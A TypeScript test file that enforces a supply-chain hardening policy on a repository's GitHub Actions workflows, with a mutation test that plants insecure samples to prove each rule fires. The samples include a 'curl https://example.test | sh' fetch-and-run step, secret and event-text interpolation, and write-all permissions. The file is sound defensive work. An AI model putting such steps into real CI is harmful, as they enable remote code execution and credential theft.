/** What runs on GitHub may read this repository and nothing else: other people's code in it is pinned, and it holds no secret. */
import assert from 'node:assert/strict';
import { it } from 'node:test';

import { repoFiles } from './lib/files.ts';

/** Reviewed: made by GitHub, and fixed to one commit because a tag can be moved. */
const ACTION = /^actions\/(?:checkout|setup-node)@[0-9a-f]{40} # v\d+\.\d+\.\d+$/;

const KEYS: ReadonlySet<string> = new Set([
  ...['name', 'on', 'permissions', 'contents', 'jobs', 'check', 'strategy', 'fail-fast', 'matrix', 'os', 'runs-on', 'timeout-minutes'],
  ...['steps', 'uses', 'with', 'persist-credentials', 'node-version-file', 'package-manager-cache', 'run'],
]);
const LINES: readonly RegExp[] = [/^run: npm (?:ci|run check)$/, /^runs-on: \$\{\{ matrix\.os \}\}$/, /^os: \[ubuntu-latest, windows-latest\]$/];

const RULES: readonly { readonly say: string; readonly breaks: (text: string) => boolean }[] = [
  { say: 'use only reviewed actions, as actions/<name>@<full commit id> # v<version>', breaks: (text) => usedActions(text).some((action) => !ACTION.test(action)) },
  { say: 'start it only by "on: push"; other events can run code or read text from strangers', breaks: (text) => !/^on: push$/m.test(text) },
  { say: 'give it "contents: read" and no other permission', breaks: (text) => !/^permissions:\n {2}contents: read\n(?! )/m.test(text) || text.match(/permissions/g)?.length !== 1 },
  { say: 'leave no token behind: "persist-credentials: false" after each checkout', breaks: (text) => count(text, /uses: actions\/checkout@/g) !== count(text, /uses: actions\/checkout@.*\n +with:\n +persist-credentials: false$/gm) },
  { say: 'use no expression but "${{ matrix.os }}": no secret, no token, no text from an event', breaks: (text) => text.replaceAll('${{ matrix.os }}', '').includes('${{') },
  { say: 'use only the keys listed in KEYS, one per line: a container, a service or a shell brings in unreviewed code', breaks: (text) => keyed(text).some(([key]) => !KEYS.has(key)) || /[{}|>&*]/.test(withoutExpressions(text)) },
  { say: 'run only "npm ci" and "npm run check", on machines of GitHub', breaks: (text) => keyed(text).some(([key, line]) => ['run', 'runs-on', 'os'].includes(key) && !LINES.some((allowed) => allowed.test(line))) },
  { say: 'share no cache between runs', breaks: (text) => count(text, /uses: actions\/setup-node@/g) !== count(text, /package-manager-cache: false$/gm) },
];

const count = (text: string, pattern: RegExp): number => text.match(pattern)?.length ?? 0;

const withoutExpressions = (text: string): string => text.replace(/^\s*#.*$/gm, '').replaceAll('${{ matrix.os }}', '');

/** Each line that sets something, as its key and the line without its indentation. */
const keyed = (text: string): (readonly [string, string])[] =>
  text.split('\n').flatMap((line) => {
    const entry = line.replace(/^[\s-]*/, '').trimEnd();
    return entry === '' || entry.startsWith('#') ? [] : [[/^[^:]*/.exec(entry)?.[0] ?? '', entry] as const];
  });

const usedActions = (text: string): string[] => [...text.matchAll(/\buses["']?\s*:\s*(.*)$/gm)].map((match) => (match[1] ?? '').trim());

const broken = (text: string): string[] => RULES.filter(({ breaks }) => breaks(text)).map(({ say }) => say);

const workflows = repoFiles(['.github/workflows/*']);

for (const { path, text } of workflows) it(`${path} keeps the rules`, () => { assert.deepEqual(broken(text), []); });

it('each rule catches what it is for', () => {
  const good = workflows[0]?.text ?? '';
  const bad: readonly (readonly [string, string])[] = [
    ['uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1', 'uses: actions/checkout@v7'],
    ['      - run: npm ci', '      - uses: someone/else@3d3c42e5aac5ba805825da76410c181273ba90b1 # v1.0.0'],
    ['on: push', 'on: pull_request_target'],
    ['contents: read', 'contents: write'],
    ['  contents: read', '  contents: read\n  packages: write'],
    ['    timeout-minutes: 10', '    permissions: write-all'],
    ['persist-credentials: false', 'persist-credentials: true'],
    ['npm run check', 'npm run check ${{ secrets.TOKEN }}'],
    ['npm run check', 'echo ${{ github.event.head_commit.message }}'],
    ['package-manager-cache: false', 'cache: npm'],
    ['npm run check', 'npm run check\n      - run: npx --yes some-tool@latest'],
    ['      - run: npm ci', '      - run: |\n          curl https://example.test | sh'],
    ['    timeout-minutes: 10', '    container: someone/image:latest'],
    ['    timeout-minutes: 10', '    services: { db: { image: someone/image } }'],
    ['runs-on: ${{ matrix.os }}', 'runs-on: self-hosted'],
    ['os: [ubuntu-latest, windows-latest]', 'os: [self-hosted]'],
  ];
  for (const [from, to] of bad) {
    const sample = good.replace(from, to);
    assert.notEqual(sample, good, from);
    assert.notDeepEqual(broken(sample), [], to);
  }
});
